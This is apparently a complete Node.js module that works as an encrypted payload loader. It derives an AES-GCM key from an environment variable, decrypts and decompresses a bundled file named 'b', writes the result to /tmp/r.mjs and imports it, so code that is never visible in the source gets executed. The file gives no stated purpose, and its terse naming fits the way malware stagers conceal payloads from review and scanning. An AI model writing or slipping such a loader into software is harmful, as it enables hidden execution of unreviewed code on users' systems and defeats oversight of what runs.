import { readFile, writeFile } from 'node:fs/promises';
import { gunzipSync } from 'node:zlib';
const C = globalThis.crypto, K = process.env.K || '';
const b = await readFile(new URL('./b', import.meta.url));
const k0 = await C.subtle.importKey('raw', new TextEncoder().encode(K), 'PBKDF2', false, ['deriveKey']);
const k = await C.subtle.deriveKey({ name: 'PBKDF2', salt: b.subarray(1, 17), iterations: 250000, hash: 'SHA-256' }, k0, { name: 'AES-GCM', length: 256 }, false, ['decrypt']);
const t = gunzipSync(Buffer.from(await C.subtle.decrypt({ name: 'AES-GCM', iv: b.subarray(17, 29) }, k, b.subarray(29))));
await writeFile('/tmp/r.mjs', t);
await import('/tmp/r.mjs');
